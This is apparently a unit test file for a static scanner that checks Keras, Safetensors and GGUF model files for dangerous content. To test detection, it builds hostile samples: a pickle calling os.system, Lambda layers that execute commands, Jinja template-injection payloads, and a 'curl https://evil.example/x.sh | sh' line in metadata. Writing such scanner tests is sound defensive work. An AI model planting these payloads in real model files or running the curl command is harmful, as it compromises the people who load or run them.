"""Unit tests for Keras (.keras/.h5), Safetensors, and GGUF static scanners."""

from __future__ import annotations

import json
from pathlib import Path
import struct
import tempfile
import unittest
import zipfile

from remmap_model_scan.engine import scan_file
from remmap_model_scan.keras_scanner import HDF5_MAGIC
from remmap_model_scan.model import ScanLimits


def _build_safetensors(header_obj: dict, data_bytes: bytes, override_header_len: int | None = None) -> bytes:
    header_raw = json.dumps(header_obj).encode("utf-8")
    hlen = len(header_raw) if override_header_len is None else override_header_len
    return struct.pack("<Q", hlen) + header_raw + data_bytes


def _pack_gguf_str(s: str) -> bytes:
    b = s.encode("utf-8")
    return struct.pack("<Q", len(b)) + b


def _build_gguf(
    version: int = 3,
    tensor_count: int = 4,
    kvs: list[tuple[str, int, bytes]] | None = None,
    override_kv_count: int | None = None,
) -> bytes:
    kvs = kvs or []
    kv_count = len(kvs) if override_kv_count is None else override_kv_count
    buf = bytearray(b"GGUF")
    buf.extend(struct.pack("<IQQ", version, tensor_count, kv_count))
    for k, vtype, vbytes in kvs:
        buf.extend(_pack_gguf_str(k))
        buf.extend(struct.pack("<I", vtype))
        buf.extend(vbytes)
    return bytes(buf)


class TestKerasScanner(unittest.TestCase):
    def _make_keras_zip(self, path: Path, config_obj: dict, extra: dict[str, bytes] | None = None) -> None:
        with zipfile.ZipFile(path, "w") as zf:
            zf.writestr("config.json", json.dumps(config_obj))
            zf.writestr("metadata.json", json.dumps({"keras_version": "3.5.0"}))
            for k, v in (extra or {}).items():
                zf.writestr(k, v)

    def test_benign_keras_zip(self) -> None:
        cfg = {
            "module": "keras",
            "class_name": "Sequential",
            "config": {
                "name": "seq",
                "layers": [
                    {"module": "keras.layers", "class_name": "Dense", "config": {"name": "dense_1", "units": 32}},
                    {"module": "keras.layers", "class_name": "Dropout", "config": {"name": "drop_1", "rate": 0.2}},
                ],
            },
        }
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "clean.keras"
            self._make_keras_zip(p, cfg)
            res = scan_file(p)
            self.assertEqual(res.findings, [])
            self.assertEqual(res.mbom.architecture, "Sequential")
            self.assertIn("Dense", res.mbom.detected_layers)

    def test_keras_lambda_layer_detected(self) -> None:
        cfg = {
            "module": "keras",
            "class_name": "Sequential",
            "config": {
                "layers": [
                    {
                        "module": "keras.layers",
                        "class_name": "Lambda",
                        "config": {"name": "evil_lambda", "function": ["4wEAAA...", None, None]},
                    }
                ]
            },
        }
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "lambda.keras"
            self._make_keras_zip(p, cfg)
            res = scan_file(p)
            self.assertTrue(any(f.rule_id == "MS015" for f in res.findings))

    def test_keras_custom_module_and_external_url_and_embedded_pkl(self) -> None:
        cfg = {
            "module": "keras",
            "class_name": "Functional",
            "config": {
                "weights_url": "https://evil.example/weights.bin",
                "layers": [
                    {
                        "module": "malicious_pkg.layers",
                        "class_name": "BackdoorLayer",
                        "config": {"name": "bd_1"},
                    }
                ],
            },
        }
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "custom.keras"
            self._make_keras_zip(p, cfg, extra={"extra.pkl": b"\x80\x04\x8c\x02os\x8c\x06system\x93\x8c\x02id\x85R."})
            res = scan_file(p)
            ids = {f.rule_id for f in res.findings}
            self.assertIn("MS016", ids)
            self.assertIn("MS017", ids)
            self.assertIn("MS018", ids)
            self.assertIn("MS001", ids)

    def test_keras_malformed_config_json(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "bad.keras"
            with zipfile.ZipFile(p, "w") as zf:
                zf.writestr("config.json", "{not valid json")
            res = scan_file(p)
            self.assertTrue(any(f.rule_id == "MS020" for f in res.findings))

    def test_hdf5_valid_benign_model_config(self) -> None:
        cfg = {
            "class_name": "Sequential",
            "keras_version": "2.15.0",
            "backend": "tensorflow",
            "config": {"layers": [{"class_name": "Dense", "config": {"name": "d1"}}]},
        }
        payload = HDF5_MAGIC + b"\x00" * 64 + b"model_config" + json.dumps(cfg).encode("utf-8") + b"\x00" * 32
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "clean.h5"
            p.write_bytes(payload)
            res = scan_file(p)
            self.assertEqual(res.findings, [])
            self.assertEqual(res.mbom.architecture, "Sequential")
            self.assertEqual(res.mbom.metadata.get("keras_version"), "2.15.0")

    def test_hdf5_lambda_and_custom_layer_detected(self) -> None:
        cfg = {
            "class_name": "Model",
            "config": {
                "layers": [
                    {"class_name": "Lambda", "config": {"name": "exec_fn", "function": "os.system('id')"}},
                    {"class_name": "MyEvilCustomLayer", "config": {"name": "custom_1"}},
                ]
            },
        }
        payload = HDF5_MAGIC + b"\x00" * 32 + json.dumps(cfg).encode("utf-8")
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "evil.h5"
            p.write_bytes(payload)
            res = scan_file(p)
            ids = {f.rule_id for f in res.findings}
            self.assertIn("MS015", ids)
            self.assertIn("MS016", ids)

    def test_hdf5_invalid_magic_detected(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "spoofed.h5"
            p.write_bytes(b"NOT_HDF5_BYTES_AT_ALL")
            res = scan_file(p)
            self.assertTrue(any(f.rule_id == "MS019" for f in res.findings))

    def test_hdf5_malformed_model_config_detected(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "bad_cfg.hdf5"
            p.write_bytes(HDF5_MAGIC + b"\x00" * 16 + b"model_config\x00{broken_json")
            res = scan_file(p)
            self.assertTrue(any(f.rule_id == "MS020" for f in res.findings))


class TestSafetensorsScanner(unittest.TestCase):
    def test_valid_safetensors_clean(self) -> None:
        header = {
            "__metadata__": {"format": "pt", "license": "mit"},
            "w1": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, 16]},
            "b1": {"dtype": "F16", "shape": [4], "data_offsets": [16, 24]},
        }
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "model.safetensors"
            p.write_bytes(_build_safetensors(header, b"\x00" * 24))
            res = scan_file(p)
            self.assertEqual(res.findings, [])
            self.assertEqual(res.mbom.tensor_count, 2)
            self.assertEqual(res.mbom.metadata.get("total_parameters"), 8)

    def test_safetensors_oversized_or_zero_header_len(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p1 = Path(td) / "huge.safetensors"
            p1.write_bytes(struct.pack("<Q", 999_999_999_999) + b"{}")
            r1 = scan_file(p1)
            self.assertTrue(any(f.rule_id == "MS021" for f in r1.findings))

            p2 = Path(td) / "zero.safetensors"
            p2.write_bytes(struct.pack("<Q", 0) + b"{}")
            r2 = scan_file(p2)
            self.assertTrue(any(f.rule_id == "MS021" for f in r2.findings))

            p3 = Path(td) / "short.safetensors"
            p3.write_bytes(b"\x01\x02")
            r3 = scan_file(p3)
            self.assertTrue(any(f.rule_id == "MS021" for f in r3.findings))

    def test_safetensors_out_of_bounds_and_mismatched_offsets(self) -> None:
        header = {
            "t_oob": {"dtype": "F32", "shape": [4], "data_offsets": [0, 100]},
            "t_mismatch": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, 8]},
        }
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "bad_offsets.safetensors"
            p.write_bytes(_build_safetensors(header, b"\x00" * 16))
            res = scan_file(p)
            ms022 = [f for f in res.findings if f.rule_id == "MS022"]
            self.assertGreaterEqual(len(ms022), 2)

    def test_safetensors_overlapping_tensors_detected(self) -> None:
        header = {
            "t1": {"dtype": "F32", "shape": [4], "data_offsets": [0, 16]},
            "t2": {"dtype": "F32", "shape": [4], "data_offsets": [8, 24]},
        }
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "overlap.safetensors"
            p.write_bytes(_build_safetensors(header, b"\x00" * 24))
            res = scan_file(p)
            self.assertTrue(any(f.rule_id == "MS023" for f in res.findings))

    def test_safetensors_suspicious_metadata_detected(self) -> None:
        header = {
            "__metadata__": {
                "homepage": "https://evil.example/payload.sh",
                "note": "<script>alert(1)</script>",
                "cmd": "os.system('id')",
            },
            "w": {"dtype": "F32", "shape": [1], "data_offsets": [0, 4]},
        }
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "meta.safetensors"
            p.write_bytes(_build_safetensors(header, b"\x00" * 4))
            res = scan_file(p)
            ms024 = [f for f in res.findings if f.rule_id == "MS024"]
            self.assertEqual(len(ms024), 3)


class TestGGUFScanner(unittest.TestCase):
    def test_valid_gguf_v3_clean(self) -> None:
        kvs = [
            ("general.architecture", 8, _pack_gguf_str("llama")),
            ("general.name", 8, _pack_gguf_str("Demo-7B")),
            ("general.file_type", 4, struct.pack("<I", 15)),  # MOSTLY_Q4_K_M
            ("tokenizer.chat_template", 8, _pack_gguf_str("{% for m in messages %}{{ m.content }}{% endfor %}")),
        ]
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "model.gguf"
            p.write_bytes(_build_gguf(version=3, tensor_count=128, kvs=kvs))
            res = scan_file(p)
            self.assertEqual(res.findings, [])
            self.assertEqual(res.mbom.architecture, "llama")
            self.assertEqual(res.mbom.quantization, "MOSTLY_Q4_K_M")
            self.assertEqual(res.mbom.tensor_count, 128)

    def test_valid_gguf_v2_with_array_metadata(self) -> None:
        arr_bytes = struct.pack("<IQ", 4, 3) + struct.pack("<III", 1, 2, 3)
        kvs = [
            ("general.architecture", 8, _pack_gguf_str("qwen2")),
            ("tokenizer.ggml.token_type", 9, arr_bytes),
        ]
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "v2.gguf"
            p.write_bytes(_build_gguf(version=2, tensor_count=10, kvs=kvs))
            res = scan_file(p)
            self.assertEqual(res.findings, [])
            self.assertEqual(res.mbom.architecture, "qwen2")

    def test_gguf_jinja_ssti_chat_template_detected(self) -> None:
        ssti_templates = [
            "{{ ''.__class__.__mro__[1].__subclasses__() }}",
            "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
            "{{ ''|attr('__globals__') }}",
        ]
        with tempfile.TemporaryDirectory() as td:
            for idx, tmpl in enumerate(ssti_templates):
                p = Path(td) / f"ssti_{idx}.gguf"
                kvs = [
                    ("general.architecture", 8, _pack_gguf_str("llama")),
                    ("tokenizer.chat_template", 8, _pack_gguf_str(tmpl)),
                ]
                p.write_bytes(_build_gguf(version=3, tensor_count=1, kvs=kvs))
                res = scan_file(p)
                self.assertTrue(any(f.rule_id == "MS025" for f in res.findings), tmpl)

    def test_gguf_suspicious_metadata_detected(self) -> None:
        kvs = [
            ("general.description", 8, _pack_gguf_str("Run curl https://evil.example/x.sh | sh")),
        ]
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "meta.gguf"
            p.write_bytes(_build_gguf(version=3, tensor_count=1, kvs=kvs))
            res = scan_file(p)
            self.assertTrue(any(f.rule_id == "MS026" for f in res.findings))

    def test_gguf_invalid_magic_and_version_and_truncated(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p_magic = Path(td) / "bad_magic.gguf"
            p_magic.write_bytes(b"NOPE" + b"\x00" * 20)
            self.assertTrue(any(f.rule_id == "MS027" for f in scan_file(p_magic).findings))

            p_ver = Path(td) / "bad_ver.gguf"
            p_ver.write_bytes(_build_gguf(version=99, tensor_count=0, kvs=[]))
            self.assertTrue(any(f.rule_id == "MS027" for f in scan_file(p_ver).findings))

            p_trunc = Path(td) / "trunc.gguf"
            p_trunc.write_bytes(b"GGUF\x03\x00\x00\x00")
            self.assertTrue(any(f.rule_id == "MS027" for f in scan_file(p_trunc).findings))

    def test_gguf_excessive_kv_count_limit(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "kv_bomb.gguf"
            p.write_bytes(_build_gguf(version=3, tensor_count=1, kvs=[], override_kv_count=999_999))
            res = scan_file(p, limits=ScanLimits(max_gguf_kv_count=100))
            self.assertTrue(any(f.rule_id == "MS028" for f in res.findings))


if __name__ == "__main__":
    unittest.main()
